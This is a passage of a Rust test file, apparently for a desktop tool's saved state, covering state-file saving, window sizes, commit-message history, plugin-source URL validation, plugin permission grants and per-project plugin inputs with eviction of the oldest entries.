    assert_eq!(state.tool_choice(Path::new("/a")), None, "最早的挤掉了");
}

#[test]
fn save_to_writes_a_temp_file_then_renames() {
    let dir = std::env::temp_dir().join(format!("winc-state-test-{}", std::process::id()));
    let path = dir.join("nested").join("state.json");
    let _ = std::fs::remove_dir_all(&dir);

    sample().save_to(&path).unwrap();
    assert_eq!(State::load_from(&path), sample());
    assert!(!path.with_extension("json.tmp").exists());
    assert_eq!(
        State::load_from(&dir.join("missing.json")),
        State::default()
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn state_path_is_separate_from_config() {
    let path = state_path().unwrap();
    assert!(path.ends_with("winc/state.json"), "{}", path.display());
    assert_ne!(Some(path), crate::config_path());
}

#[test]
fn window_frames_need_a_usable_size_and_may_have_no_position() {
    let read = |text: &str| State::parse(text).window;
    let frame = read(r#"{"window":{"width":800,"height":600,"scale":1}}"#).unwrap();
    assert_eq!(frame.position, None);
    assert!(!frame.maximized);
    assert_eq!(
        read(r#"{"window":{"width":0,"height":600,"scale":1}}"#),
        None
    );
    assert_eq!(read(r#"{"window":{"width":800,"height":600}}"#), None);
    assert_eq!(read(r#"{"window":"nothing"}"#), None);
}

/// 提交过的信息：相同的移到最前，最多留 `MAX_COMMIT_MESSAGES` 条。
#[test]
fn commit_messages_keep_the_newest_without_repeats() {
    let mut state = State::default();
    for i in 0..MAX_COMMIT_MESSAGES + 5 {
        state.remember_commit_message(&format!("m{i}"));
    }
    state.remember_commit_message("m10");
    state.remember_commit_message("");
    assert_eq!(state.commit_messages.len(), MAX_COMMIT_MESSAGES);
    assert_eq!(state.commit_messages[0], "m10");
    assert_eq!(
        state.commit_messages.iter().filter(|m| *m == "m10").count(),
        1
    );
}

#[test]
fn plugin_sources_ignore_invalid_urls_and_commits() {
    let text = r#"{
        "pluginSources": {
            "acme.ok": {
                "url": "https://example.com/plugin.git",
                "commit": "0123456789abcdef0123456789abcdef01234567"
            },
            "acme.cjk": {
                "url": "https://example.com/插件",
                "commit": "0123456789abcdef0123456789abcdef01234567"
            },
            "acme.http": {
                "url": "http://example.com/plugin.git",
                "commit": "0123456789abcdef0123456789abcdef01234567"
            },
            "acme.secret": {
                "url": "https://user:token@example.com/plugin.git",
                "commit": "0123456789abcdef0123456789abcdef01234567"
            },
            "acme.file": {
                "url": "file:///tmp/plugin",
                "commit": "0123456789abcdef0123456789abcdef01234567"
            },
            "acme.badcommit": {
                "url": "https://example.com/plugin.git",
                "commit": "not-a-hash"
            }
        }
    }"#;
    let state = State::parse(text);
    assert_eq!(
        state.plugin_source("acme.ok"),
        Some(&PluginSource {
            url: "https://example.com/plugin.git".into(),
            commit: "0123456789abcdef0123456789abcdef01234567".into(),
            path: None,
        })
    );
    for id in ["acme.http", "acme.secret", "acme.file", "acme.badcommit"] {
        assert_eq!(state.plugin_source(id), None, "{id}");
    }
    assert!(state.has_plugin_source_url("https://example.com/plugin.git"));
    assert!(state.has_plugin_source_url("https://EXAMPLE.COM/plugin"));
    assert!(state.has_plugin_source_url("https://example.com/plugin.git/"));
    assert!(state.has_plugin_source_url("https://example.com/插件"));
    assert!(state.has_plugin_source_url("https://EXAMPLE.COM/插件.GIT/"));
    assert!(!state.has_plugin_source_url("https://example.com/other.git"));
    assert!(!state.has_plugin_source_url("https://example.com/其他插件"));
    // GitHub 的所有者和仓库名不区分大小写，其他主机的路径区分。
    let source = |url: &str| PluginSource {
        url: url.into(),
        commit: "0123456789abcdef0123456789abcdef01234567".into(),
        path: None,
    };
    assert!(
        source("https://github.com/Acme/Plugins")
            .same_repository("https://GitHub.com/acme/plugins.git")
    );
    assert!(
        !source("https://example.com/Acme/Plugins")
            .same_repository("https://example.com/acme/plugins")
    );
}

#[test]
fn approved_plugins_round_trip_empty_permissions() {
    let mut state = State::default();
    state.approve_plugin("acme.theme", "1.0.0", &[]);
    let parsed = State::parse(&state.to_json());
    assert_eq!(
        parsed.plugin_grants("acme.theme", "1.0.0", &[]),
        Some(&[][..])
    );
    assert_eq!(parsed.plugin_grants("acme.theme", "1.1.0", &[]), None);
}

/// 版本变化后再次批准时，仍声明的已撤销权限保持撤销，新声明的权限被授予。
#[test]
fn approving_again_keeps_revoked_permissions() {
    use crate::plugin::Permission;
    let (git, make) = (
        Permission::Program("git".into()),
        Permission::Program("make".into()),
    );
    let mut state = State::default();
    let first = std::slice::from_ref(&git);
    state.approve_plugin("acme.cpp", "1.0.0", first);
    state.set_plugin_grant("acme.cpp", "1.0.0", first, &git, false);
    let declared = [git.clone(), make.clone()];
    state.approve_plugin("acme.cpp", "1.1.0", &declared);
    assert_eq!(
        state.plugin_grants("acme.cpp", "1.1.0", &declared),
        Some(&[make][..])
    );
}

#[test]
fn plugin_inputs_round_trip_and_limit_to_fifty_projects() {
    let mut state = State::default();
    let project_a = PathBuf::from("/work/alpha");
    let project_b = PathBuf::from("/work/beta");
    let warn = Json::Array(vec![Json::String("-Wall".into())]);
    state.remember_plugin_inputs(
        Some(&project_a),
        "acme.cpp",
        BTreeMap::from([
            ("output".into(), Json::String("build/main".into())),
            ("jobs".into(), Json::Number(8.0)),
            ("debug".into(), Json::Bool(true)),
            ("warn".into(), warn.clone()),
        ]),
        false,
    );
    state.remember_plugin_inputs(
        None,
        "acme.cpp",
        BTreeMap::from([("target".into(), Json::String("standalone".into()))]),
        false,
    );
    state.remember_plugin_inputs(
        Some(&project_a),
        "acme.cpp",
        BTreeMap::from([("std".into(), Json::String("c++20".into()))]),
        false,
    );

    let parsed = State::parse(&state.to_json());
    let saved_a = parsed.plugin_inputs(Some(&project_a), "acme.cpp").unwrap();
    assert_eq!(
        saved_a.get("output"),
        Some(&Json::String("build/main".into()))
    );
    assert_eq!(saved_a.get("jobs"), Some(&Json::Number(8.0)));
    assert_eq!(saved_a.get("debug"), Some(&Json::Bool(true)));
    assert_eq!(saved_a.get("warn"), Some(&warn));
    assert_eq!(saved_a.get("std"), Some(&Json::String("c++20".into())));
    assert_eq!(
        parsed
            .plugin_inputs(None, "acme.cpp")
            .and_then(|map| map.get("target")),
        Some(&Json::String("standalone".into()))
    );

    // 超过 50 个项目时按最近使用顺序淘汰最旧的项目。
    let mut lru = State::default();
    for i in 0..=MAX_PLUGIN_INPUT_PROJECTS {
        let dir = PathBuf::from(format!("/work/p{i}"));
        lru.remember_plugin_inputs(
            Some(&dir),
            "acme.cpp",
            BTreeMap::from([("target".into(), Json::String(format!("t{i}")))]),
            true,
        );
    }
    let parsed_lru = State::parse(&lru.to_json());
    assert!(
        parsed_lru
            .plugin_inputs(Some(Path::new("/work/p0")), "acme.cpp")
            .is_none()
    );
    assert!(
        parsed_lru
            .plugin_inputs(Some(Path::new("/work/p1")), "acme.cpp")
            .is_some()
    );
    assert!(
        parsed_lru
            .plugin_inputs(
                Some(Path::new(&format!("/work/p{MAX_PLUGIN_INPUT_PROJECTS}"))),
                "acme.cpp"
            )
            .is_some()
    );

    // 重新访问旧项目后再新增项目，被访问的旧项目不会被淘汰。
    lru.touch_plugin_inputs(Some(Path::new("/work/p1")));
    lru.remember_plugin_inputs(
        Some(&project_b),
        "acme.cpp",
        BTreeMap::from([("target".into(), Json::String("beta".into()))]),
        true,
    );
    assert!(
        lru.plugin_inputs(Some(Path::new("/work/p1")), "acme.cpp")
            .is_some()
    );
    assert!(
        lru.plugin_inputs(Some(Path::new("/work/p2")), "acme.cpp")
            .is_none()
    );

    lru.forget_plugin_inputs(Some(&project_b), "acme.cpp");
    assert!(lru.plugin_inputs(Some(&project_b), "acme.cpp").is_none());

    // 空的记住值表示该项目已确认过输入，写回后仍然保留。
    lru.remember_plugin_inputs(Some(&project_b), "acme.cpp", BTreeMap::new(), true);
    let confirmed = State::parse(&lru.to_json());
    assert_eq!(
        confirmed.plugin_inputs(Some(&project_b), "acme.cpp"),
        Some(&BTreeMap::new())
    );

    // 容错读取忽略非法插件标识、非法键和非法值类型。
    let dirty = r#"{
        "pluginInputs": [
            {
                "project": "/work/clean",
                "plugins": {
                    "BadID": { "ok": "x" },
                    "acme.cpp": {
                        "ok": "hello",
                        "1bad": "no",
                        "nested": { "a": 1 },
                        "flag": false,
                        "count": 4
                    }
                }
            },
            "ignored"
        ]
    }"#;
    let tolerant = State::parse(dirty);
    let values = tolerant
        .plugin_inputs(Some(Path::new("/work/clean")), "acme.cpp")
        .unwrap();
    assert_eq!(values.len(), 3);
    assert_eq!(values.get("ok"), Some(&Json::String("hello".into())));
    assert_eq!(values.get("flag"), Some(&Json::Bool(false)));
    assert_eq!(values.get("count"), Some(&Json::Number(4.0)));
}
